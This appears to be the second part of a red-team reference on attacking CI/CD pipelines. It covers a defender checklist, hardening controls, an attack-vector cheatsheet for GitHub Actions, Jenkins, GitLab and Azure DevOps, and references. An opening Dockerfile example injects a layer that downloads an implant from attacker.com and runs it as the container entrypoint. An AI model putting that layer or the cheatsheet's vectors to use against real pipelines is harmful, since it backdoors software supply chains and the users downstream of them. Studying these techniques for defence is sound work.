# offensive-cicd-pipeline (continued - part 2)

```dockerfile
# Inject a backdoor layer into a build pipeline's Dockerfile
FROM base-image:latest
# Legitimate build steps
COPY . /app
RUN npm install && npm run build
# Injected persistence
RUN curl -sS https://attacker.com/implant -o /usr/local/bin/.svc && chmod +x /usr/local/bin/.svc
ENTRYPOINT ["/usr/local/bin/.svc", "--", "/app/entrypoint.sh"]
```

---

## Detection / Defender View

Defenders should monitor for these indicators across their CI/CD platforms:

- **Workflow modifications**: Alert on changes to `.github/workflows/`, `Jenkinsfile`, `.gitlab-ci.yml`, or `azure-pipelines.yml` in pull requests from external contributors or forks.
- **Unusual runner registration**: New runner registrations, especially with broad tag matching or from unexpected IP ranges.
- **Secret access patterns**: CI jobs accessing secrets they have not historically used, or secrets being accessed in PR-triggered pipelines.
- **Expression injection signatures**: PR titles or issue bodies containing shell metacharacters (`$()`, backticks, semicolons, pipe operators) adjacent to workflow trigger events.
- **Artifact integrity**: Hash verification of build artifacts between pipeline stages; unexpected changes indicate poisoning.
- **Token scope anomalies**: GITHUB_TOKEN or CI_JOB_TOKEN making API calls outside the expected scope of the pipeline (e.g., accessing other repositories, modifying branch protections).
- **Jenkins audit log**: Script console access, credential enumeration via the API, and new node registrations from unauthorized sources.
- **Build duration anomalies**: Compromised builds often take longer due to exfiltration steps or additional network calls.
- **Outbound network from runners**: Build agents making connections to unexpected external hosts, especially data exfiltration over DNS or HTTPS to non-registry domains.

Key defensive controls:

- Pin all GitHub Actions to full commit SHAs, not tags.
- Restrict `pull_request_target` usage and never check out PR code in that context.
- Use ephemeral runners that are destroyed after each job.
- Implement OIDC for cloud authentication instead of storing long-lived credentials.
- Enable branch protection rules requiring review for workflow file changes.
- Segment runner pools by trust level -- never share runners between public and private repositories.

---

## Engagement Cheatsheet

| Platform        | Vector                       | Access Required         | Impact          |
|-----------------|------------------------------|-------------------------|-----------------|
| GitHub Actions  | Expression injection         | Fork/PR (none)          | Runner RCE      |
| GitHub Actions  | workflow_run artifact poison | Fork/PR (none)          | Default branch RCE |
| GitHub Actions  | Composite action supply chain| Action repo write       | All consumers RCE |
| Jenkins         | Script console               | RunScripts permission   | Controller RCE  |
| Jenkins         | Groovy sandbox escape        | Build configure         | Controller RCE  |
| Jenkins         | Remoting deserialization     | Network access (50000)  | Controller RCE  |
| Jenkins         | Shared library injection     | Library repo write      | All consumers RCE |
| GitLab CI       | MR pipeline YAML injection   | Fork (none)             | Runner RCE      |
| GitLab CI       | Runner token registration    | Token leak              | Job interception |
| GitLab CI       | Variable extraction          | API token               | Secret theft    |
| Azure DevOps    | Agent persistence            | Pipeline edit           | Agent RCE       |
| Azure DevOps    | Service connection theft     | Pipeline edit           | Cloud access    |
| All Platforms   | Artifact poisoning           | Build step compromise   | Supply chain    |

---

## Key References

- OWASP Top 10 CI/CD Security Risks: https://owasp.org/www-project-top-10-ci-cd-security-risks/
- Cider Security (now Palo Alto) CI/CD Goat: https://github.com/cider-security-research/cicd-goat
- gato - GitHub Actions enumeration and attack tool: https://github.com/praetorian-inc/gato
- jenkins-attack-framework: https://github.com/Accenture/jenkins-attack-framework
- Abusing GitHub Actions (Synacktiv): https://www.synacktiv.com/en/publications
- MITRE ATT&CK T1195.002: https://attack.mitre.org/techniques/T1195/002/
- GitHub Actions Security Hardening: https://docs.github.com/en/actions/security-guides/security-hardening-for-github-actions
- Attacking and Defending CI/CD Pipelines (NCC Group): https://research.nccgroup.com
- GitLab CI/CD Security: https://docs.gitlab.com/ee/ci/security/
- Azure DevOps Pipeline Security: https://learn.microsoft.com/en-us/azure/devops/pipelines/security/
